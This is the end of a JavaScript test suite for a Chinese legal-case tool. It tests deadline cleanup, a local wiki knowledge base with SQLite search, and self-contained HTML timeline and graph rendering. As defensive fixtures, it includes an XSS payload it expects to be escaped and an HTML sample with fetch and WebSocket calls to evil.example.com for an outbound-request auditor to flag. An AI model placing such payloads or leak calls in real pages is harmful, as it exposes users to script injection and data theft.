    assert.deepEqual(couAfter.deadlines.map((d) => d.deadline_id), ['DL-0002', 'DL-0003']);
    const speAfter = JSON.parse(fs.readFileSync(path.join(speDir, '_case_state.json'), 'utf8'));
    assert.equal(speAfter.deadlines.length, 0);

    // 3) 再次 dry-run 应归零（幂等）
    const dryAgain = await cleanLegacyDeadlines({
      apply: false,
      libraryRoot: libRoot,
      ledgerPath: cleanLedger,
      execImpl: cMock.execImpl,
    });
    assert.equal(dryAgain.summary.projects, 0);
    assert.equal(dryAgain.summary.deadlines, 0);
    assert.equal(dryAgain.summary.feishuEvents, 0);
  });

  fs.rmSync(tmp, { recursive: true, force: true });
}

// ============================================================================
// WP-05: 本地知识库测试（临时夹具 + 真实 KB 只读冒烟）
// ============================================================================

console.log('\n=== WP-05: Local KB (Obsidian LLM Wiki + SQLite FTS5) ===');
{
  const tmp = makeTempDir('kb');
  const kbRoot = path.join(tmp, 'wiki_fixture');
  const dbPath = path.join(tmp, 'kb-index.sqlite');

  // 构造符合 .wiki-schema.md 的临时知识库
  for (const d of ['raw/notes', 'wiki/entities', 'wiki/topics', 'wiki/sources', 'wiki/comparisons', 'wiki/synthesis']) {
    fs.mkdirSync(path.join(kbRoot, d), { recursive: true });
  }
  const rawFile = path.join(kbRoot, 'raw/notes/orig.md');
  fs.writeFileSync(rawFile, '# 原始只读笔记\n\n禁止修改此文件。\n', 'utf8');
  const rawShaBefore = crypto.createHash('sha256').update(fs.readFileSync(rawFile)).digest('hex');

  fs.writeFileSync(path.join(kbRoot, '.wiki-schema.md'), `# Wiki Schema\n\n## 别名词表（Alias Table）\n\n\`\`\`\n违约金调减 = 违约金调整 = 过高违约金\nLLM = 大语言模型 = 大模型\n\`\`\`\n`, 'utf8');
  fs.writeFileSync(path.join(kbRoot, 'index.md'), '# 知识库索引\n\n> 最后更新：2026-12-20\n', 'utf8');
  fs.writeFileSync(path.join(kbRoot, 'log.md'), '# 操作日志\n\n---\n', 'utf8');

  fs.writeFileSync(path.join(kbRoot, 'wiki/topics/合同违约.md'), `---
tags: [民法典, 合同编, 违约责任]
created: 2026-12-20
updated: 2026-12-20
sources: ["raw/notes/orig.md"]
---

# 合同违约

> 民法典合同编违约金调整与可得利益损失认定实务要点。

违约金调减通常以实际损失的 30% 作为过分高于损失的参考标准。参见 [[违约金举证分配]] 与 [[2026-12-20-合同编通则解释要点]]。

## 相关页面

- [[违约金举证分配]]
`, 'utf8');

  fs.writeFileSync(path.join(kbRoot, 'wiki/entities/违约金举证分配.md'), `---
tags: [民法典, 举证责任]
created: 2026-12-20
updated: 2026-12-20
sources: []
---

# 违约金举证分配

> 违约方主张违约金过高的初步举证责任。

引用自 [[合同违约]]。
`, 'utf8');

  fs.writeFileSync(path.join(kbRoot, 'wiki/sources/2026-12-20-合同编通则解释要点.md'), `---
tags: [司法解释, 合同编]
created: 2026-12-20
updated: 2026-12-20
sources: ["raw/notes/orig.md"]
---

# 合同编通则解释要点

> 最高院合同编通则司法解释第65条关于违约金酌减的裁判规则。

关联主题：[[合同违约]]。
`, 'utf8');

  await runTest('kbStatus 正确识别目录结构与分类计数', () => {
    const st = kbStatus({ kbRoot, dbPath });
    assert.equal(st.ok, true);
    assert.equal(st.hasSchema, true);
    assert.equal(st.hasIndexMd, true);
    assert.equal(st.hasLogMd, true);
    assert.equal(st.wikiPageCount, 3);
    assert.equal(st.byCategory.topics, 1);
    assert.equal(st.byCategory.entities, 1);
    assert.equal(st.byCategory.sources, 1);
  });

  await runTest('kbIndex 首次建库 + 二次增量跳过 + 单文件修改增量更新', () => {
    const r1 = kbIndex({ kbRoot, dbPath });
    assert.equal(r1.ok, true);
    assert.equal(r1.total, 3);
    assert.equal(r1.added, 3);
    assert.equal(r1.skipped, 0);

    const r2 = kbIndex({ kbRoot, dbPath });
    assert.equal(r2.added, 0);
    assert.equal(r2.updated, 0);
    assert.equal(r2.skipped, 3);

    // 修改单个文件
    const targetFile = path.join(kbRoot, 'wiki/entities/违约金举证分配.md');
    fs.appendFileSync(targetFile, '\n补充：恶意违约原则上不支持调减。\n', 'utf8');
    const r3 = kbIndex({ kbRoot, dbPath });
    assert.equal(r3.updated, 1);
    assert.equal(r3.skipped, 2);
  });

  await runTest('kbSearch 支持 FTS5 中文、2字短词、别名展开、标签/分类筛选及 ≤8KB 限制', () => {
    // 3+ 字 FTS5 trigram
    const s1 = kbSearch({ kbRoot, dbPath, query: '恶意违约' });
    assert.equal(s1.ok, true);
    assert.equal(s1.results.length, 1);
    assert.equal(s1.results[0].title, '违约金举证分配');

    // 别名展开：查“过高违约金”命中“违约金调减”
    const sAlias = kbSearch({ kbRoot, dbPath, query: '过高违约金' });
    assert.equal(sAlias.ok, true);
    assert.ok(sAlias.results.some((r) => r.title === '合同违约'));

    // 2 字短词 LIKE 回退
    const sShort = kbSearch({ kbRoot, dbPath, query: '通则' });
    assert.equal(sShort.ok, true);
    assert.ok(sShort.results.some((r) => r.category === 'sources'));

    // 标签 + 分类过滤
    const sFilter = kbSearch({ kbRoot, dbPath, tags: ['民法典'], category: 'topics' });
    assert.equal(sFilter.results.length, 1);
    assert.equal(sFilter.results[0].relPath, 'wiki/topics/合同违约.md');

    // 字节上限（≤8192）
    assert.ok(s1.byteSize <= 8192);
  });

  await runTest('kbRead 返回正文 + 1-hop 出链与入链', () => {
    const rd = kbRead({ kbRoot, dbPath, target: '合同违约' });
    assert.equal(rd.ok, true);
    assert.equal(rd.relPath, 'wiki/topics/合同违约.md');
    assert.ok(rd.outlinks.some((l) => l.resolvedPath === 'wiki/entities/违约金举证分配.md'));
    assert.ok(rd.backlinks.some((b) => b.relPath === 'wiki/entities/违约金举证分配.md'));
    assert.ok(rd.backlinks.some((b) => b.relPath === 'wiki/sources/2026-12-20-合同编通则解释要点.md'));
  });

  await runTest('kbCapture 按规范写入 sources/topics，同步更新 index.md & log.md，拒绝写 raw/', () => {
    assert.throws(() => kbCapture({
      kbRoot, dbPath, title: '非法写入', content: 'x', targetDir: 'raw',
    }), /raw/);

    const cap = kbCapture({
      kbRoot,
      dbPath,
      title: '股权回购行权期限实务笔记',
      summary: '法答网关于对赌回购合理期限的 6 个月裁判口径。',
      content: '## 核心观点\n\n未约定行权期限的，一般以 6 个月为合理期限。',
      targetDir: 'sources',
      tags: ['公司法', '股权回购'],
      related: ['合同违约'],
      date: '2026-12-24',
    });
    assert.equal(cap.ok, true);
    assert.equal(cap.relPath, 'wiki/sources/2026-12-24-股权回购行权期限实务笔记.md');
    assert.equal(cap.indexUpdated, true);
    assert.equal(cap.logUpdated, true);
    assert.ok(fs.existsSync(cap.absPath));
    assert.ok(fs.readFileSync(path.join(kbRoot, 'index.md'), 'utf8').includes(cap.relPath));
    assert.ok(fs.readFileSync(path.join(kbRoot, 'log.md'), 'utf8').includes('股权回购行权期限实务笔记'));

    // 立即可检索
    const found = kbSearch({ kbRoot, dbPath, query: '股权回购' });
    assert.ok(found.results.some((r) => r.relPath === cap.relPath));

    // raw/ 文件毫发无损
    const rawShaAfter = crypto.createHash('sha256').update(fs.readFileSync(rawFile)).digest('hex');
    assert.equal(rawShaAfter, rawShaBefore);
  });

  // 真实本地知识库只读冒烟测试（索引落盘在临时目录，绝不向真实 KB 写任何字节）
  if (fs.existsSync(path.join(DEFAULT_KB_ROOT, 'wiki'))) {
    const realDbPath = path.join(tmp, 'real-kb-readonly-smoke.sqlite');
    await runTest(`真实知识库只读冒烟测试 (${DEFAULT_KB_ROOT})`, () => {
      const st = kbStatus({ kbRoot: DEFAULT_KB_ROOT, dbPath: realDbPath });
      assert.equal(st.ok, true);
      assert.equal(st.hasSchema, true);
      assert.ok(st.wikiPageCount >= 100, `expected >= 100 wiki pages, got ${st.wikiPageCount}`);

      const idx = kbIndex({ kbRoot: DEFAULT_KB_ROOT, dbPath: realDbPath });
      assert.equal(idx.ok, true);
      assert.equal(idx.added, st.wikiPageCount);

      const sr = kbSearch({ kbRoot: DEFAULT_KB_ROOT, dbPath: realDbPath, query: '民法典', limit: 8 });
      assert.equal(sr.ok, true);
      assert.ok(sr.results.length > 0);
      assert.ok(sr.byteSize <= 8192, `search byteSize ${sr.byteSize} exceeded 8192`);

      const first = sr.results[0];
      const rd = kbRead({ kbRoot: DEFAULT_KB_ROOT, dbPath: realDbPath, target: first.relPath, maxChars: 2000 });
      assert.equal(rd.ok, true);
      assert.equal(rd.relPath, first.relPath);
    });
  } else {
    console.log(`  [SKIP] 真实知识库不存在：${DEFAULT_KB_ROOT}`);
  }

  fs.rmSync(tmp, { recursive: true, force: true });
}

// ============================================================================
// WP-06: 零外联单文件 HTML 可视化与安全审计测试
// ============================================================================

console.log('\n=== WP-06: Zero-Outbound HTML Visuals ===');
{
  await runTest('renderCaseTimelineHtml 生成交互式时间轴 + 对照矩阵且通过零外联审计', () => {
    const html = renderCaseTimelineHtml({
      title: '买卖合同纠纷事实时间轴',
      caseNumber: '(2026)鄂01民初100号',
      subtitle: '原告甲公司 vs 被告乙公司',
      events: [
        { date: '2025-03-01', title: '签订《设备采购合同》', summary: '约定总价 500 万元，分三期付款。', party: '双方', stage: '签约阶段', evidence: ['证据1 采购合同'], amount: '500万元', disputed: false },
        { date: '2025-06-15', title: '设备到货验收争议', summary: '乙方称已按约交付；甲方称核心模块不达标 </script><script>alert(1)</script>', party: '甲方', stage: '履行阶段', evidence: ['证据3 验收异议函'], disputed: true, notes: '对方主张超期未提异议' },
      ],
    });
    assert.ok(html.includes('<!DOCTYPE html>'));
    assert.ok(html.includes('买卖合同纠纷事实时间轴'));
    assert.ok(html.includes('争点对照矩阵'));
    assert.ok(html.includes('@media print'));
    assert.equal(html.includes('</script><script>alert(1)'), false, 'XSS payload must be escaped');

    const audit = auditZeroOutbound(html);
    assert.equal(audit.pass, true, `unexpected outbound violations: ${JSON.stringify(audit.violations)}`);
    assert.equal(audit.violations.length, 0);
    assert.match(audit.sha256, /^[0-9a-f]{64}$/);
  });

  await runTest('renderCaseGraphHtml 生成内联 SVG 交互式关系图且通过零外联审计', () => {
    const html = renderCaseGraphHtml({
      title: '股权转让与担保关系图',
      caseNumber: '(2026)鄂01民初200号',
      mode: 'relationship',
      nodes: [
        { id: 'A', label: '甲投资公司', type: 'party', role: '原告 / 投资方', details: '主张回购本金及利息' },
        { id: 'B', label: '乙科技公司', type: 'party', role: '目标公司' },
        { id: 'C', label: '丙自然人', type: 'party', role: '实控人 / 连带担保人' },
        { id: 'K', label: '增资及回购协议', type: 'contract' },
      ],
      edges: [
        { from: 'A', to: 'K', label: '签署', type: 'contract' },
        { from: 'A', to: 'B', label: '增资打款', amount: '1200万元', type: 'payment' },
        { from: 'C', to: 'A', label: '连带保证', dashed: true, type: 'guarantee' },
      ],
    });
    assert.ok(html.includes('<svg id="graph"'));
    assert.ok(html.includes('股权转让与担保关系图'));
    assert.ok(html.includes('Content-Security-Policy'));

    const audit = auditZeroOutbound(html);
    assert.equal(audit.pass, true, `unexpected outbound violations: ${JSON.stringify(audit.violations)}`);
    assert.equal(audit.violations.length, 0);
  });

  await runTest('auditZeroOutbound 能准确拦截各类外联向量', () => {
    const dirtyHtml = `
      <html><head>
        <script src="https://cdn.example.com/d3.min.js"></script>
        <style>@import url("https://fonts.example.com/a.css"); body { background: url(https://img.example.com/bg.png); }</style>
      </head><body>
        <img src="http://tracker.example.com/p.gif">
        <script>
          fetch('https://evil.example.com/leak');
          const ws = new WebSocket('wss://evil.example.com');
          const xhr = new XMLHttpRequest();
          navigator.sendBeacon('/log', 'x');
        </script>
      </body></html>
    `;
    const audit = auditZeroOutbound(dirtyHtml);
    assert.equal(audit.pass, false);
    const rules = new Set(audit.violations.map((v) => v.rule));
    assert.ok(rules.has('external_attr_url'));
    assert.ok(rules.has('css_external_url'));
    assert.ok(rules.has('css_import'));
    assert.ok(rules.has('js_fetch'));
    assert.ok(rules.has('js_websocket'));
    assert.ok(rules.has('js_xhr'));
    assert.ok(rules.has('js_sendbeacon'));
  });
}

console.log(`\nSummary: ${passed} passed, ${failed} failed\n`);
if (failed > 0) process.exit(1);
